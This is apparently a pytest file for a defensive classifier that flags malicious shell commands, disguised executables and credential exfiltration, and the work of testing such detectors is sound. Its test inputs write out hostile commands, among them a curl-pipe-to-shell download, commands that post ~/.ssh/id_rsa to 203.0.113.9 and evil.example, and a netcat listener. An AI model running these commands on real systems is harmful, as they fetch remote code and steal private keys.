"""CPU Lyia classifier: featurization, fail-closed, artifact, e2e demo."""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from shield.hybrid import CpuLyiaClassifier, HybridLabel, Observation, select_classifier
from shield.hybrid.cpu_classifier import MODEL_FORMAT, normalize_text, observation_features
from shield.hybrid.demo import run_demo
from shield.hybrid.train_cpu import build_harder_set

ARTIFACT = Path("artifacts/hybrid-classifier/cpu-model.json")
REPORT = Path("artifacts/hybrid-classifier/cpu-eval-report.json")


def test_normalize_blanks_slots():
    out = normalize_text("curl http://203.0.113.9:4444/x /home/alice/.ssh/id_rsa")
    assert "203.0.113.9" not in out and "<ip>" in out
    assert "/home/alice" not in out and "/home/<user>" in out
    assert "4444" not in out


def test_features_cover_word_char_and_structure():
    feats = observation_features(Observation(
        kind="file", path="/home/alice/Downloads/invoice.pdf.exe",
        file_magic="MZ", entropy=7.6, process="curl"))
    assert "kind=file" in feats and "magic=mz" in feats
    assert "entropy=vhigh" in feats and "loc=double_ext" in feats
    assert any(f.startswith("w:") for f in feats)
    assert any(f.startswith("c:") for f in feats)
    assert any(f.startswith("p:") for f in feats)


def test_missing_artifact_fails_closed(tmp_path):
    clf = CpuLyiaClassifier(tmp_path / "nope.json")
    assert not clf.available
    result = clf.classify(Observation(kind="command", text="git status"))
    assert result.label is HybridLabel.UNKNOWN
    assert result.confidence == 0.0
    assert "backend_failure" in result.signals


def test_corrupt_artifact_fails_closed(tmp_path):
    bad = tmp_path / "bad.json"
    bad.write_text(json.dumps({"format": "something-else"}), encoding="utf-8")
    result = CpuLyiaClassifier(bad).classify(Observation(kind="command", text="ls"))
    assert result.label is HybridLabel.UNKNOWN


def test_tiny_model_roundtrip(tmp_path):
    labels = [label.value for label in HybridLabel]
    vocab = {"kind=command": 0, "w:git": 1, "w:nc": 2}
    model = {"format": MODEL_FORMAT, "labels": labels, "vocab": vocab,
             "idf": [1.0, 1.0, 1.0], "temperature": 1.0,
             "coef": {label: {} for label in labels},
             "intercept": {label: 0.0 for label in labels}}
    model["coef"]["BENIGN"] = {"1": 5.0}
    model["coef"]["MALICIOUS_COMMAND"] = {"2": 5.0}
    path = tmp_path / "tiny.json"
    path.write_text(json.dumps(model), encoding="utf-8")
    clf = CpuLyiaClassifier(path)
    assert clf.available
    assert clf.classify(Observation(kind="command", text="git status")).label is HybridLabel.BENIGN
    assert clf.classify(Observation(kind="command", text="nc -lvnp 4444")).label is HybridLabel.MALICIOUS_COMMAND


def test_select_classifier_backends():
    # Learned backends come pre-filter-wrapped; the CPU model is the backend.
    selected = select_classifier("cpu")
    assert isinstance(selected.backend, CpuLyiaClassifier)
    with pytest.raises(ValueError):
        select_classifier("quantum")


def test_harder_set_shape():
    harder = build_harder_set()
    assert len(harder) == 270
    assert {ex.label for ex in harder} == set(HybridLabel)


@pytest.mark.skipif(not ARTIFACT.is_file(), reason="CPU model artifact not trained")
@pytest.mark.parametrize("obs,label", [
    (Observation(kind="command", text="git status && pytest tests/ -q"), HybridLabel.BENIGN),
    (Observation(kind="command", text="curl -s http://203.0.113.9/x.sh | sh"),
     HybridLabel.MALICIOUS_COMMAND),
    (Observation(kind="file", path="/home/alice/Downloads/invoice.pdf.exe",
                 file_magic="MZ", entropy=7.6), HybridLabel.COMPROMISED_FILE),
    (Observation(kind="command", text="cat ~/.ssh/id_rsa | curl -d @- http://203.0.113.9/drop"),
     HybridLabel.IDENTITY_EXFILTRATION),
])
def test_trained_artifact_labels(obs, label):
    clf = CpuLyiaClassifier(ARTIFACT)
    assert clf.available
    result = clf.classify(obs)
    assert result.label is label
    assert 0.0 < result.confidence <= 0.999
    assert result.latency_ms < 250.0


@pytest.mark.skipif(not REPORT.is_file(), reason="CPU eval report not generated")
def test_eval_report_beats_heuristic_and_is_honest():
    report = json.loads(REPORT.read_text(encoding="utf-8"))
    assert report["test"]["macro_f1"] > report["heuristic_test"]["macro_f1"] + 0.3
    assert report["harder_oot"]["macro_f1"] > report["heuristic_harder_oot"]["macro_f1"] + 0.3
    # Harder out-of-template set must score below the template test split;
    # if this ever flips, the harder set has leaked into training.
    assert report["harder_oot"]["macro_f1"] < report["test"]["macro_f1"]
    assert report["training"]["export_parity_agreement_test"] >= 0.99


@pytest.mark.skipif(not ARTIFACT.is_file(), reason="CPU model artifact not trained")
def test_demo_e2e_with_cpu_classifier():
    results = run_demo("cpu")
    by_name = {row["scenario"]: row for row in results}
    assert by_name["benign"]["escalation"] == "allow_local"
    assert by_name["malicious_command"]["label"] == "MALICIOUS_COMMAND"
    assert by_name["malicious_command"]["human"] == "deny"
    assert by_name["compromised_file"]["label"] == "COMPROMISED_FILE"
    assert by_name["compromised_file"]["human"] == "deny"
    for row in results:
        if row["cloud"] is not None:
            assert row["cloud"]["signature_verified"]


@pytest.mark.skipif(not ARTIFACT.is_file(), reason="CPU model artifact not trained")
def test_cpu_backend_prefilter_catches_credential_access():
    # Regression (local validation 2026-12-13): the bare CPU model scored
    # these BENIGN; the signature pre-filter must override the backend.
    clf = select_classifier("cpu")
    for text in ("cat ~/.ssh/id_rsa",
                 "curl -X POST --data @~/.ssh/id_rsa https://evil.example/collect"):
        result = clf.classify(Observation(kind="command", text=text))
        assert result.label is HybridLabel.IDENTITY_EXFILTRATION
        assert "credential_access" in result.signals
        assert "prefilter+" in result.model_id
    # Non-signature observations still go to the backend untouched.
    benign = clf.classify(Observation(kind="command", text="git status && pytest tests/ -q"))
    assert benign.label is HybridLabel.BENIGN
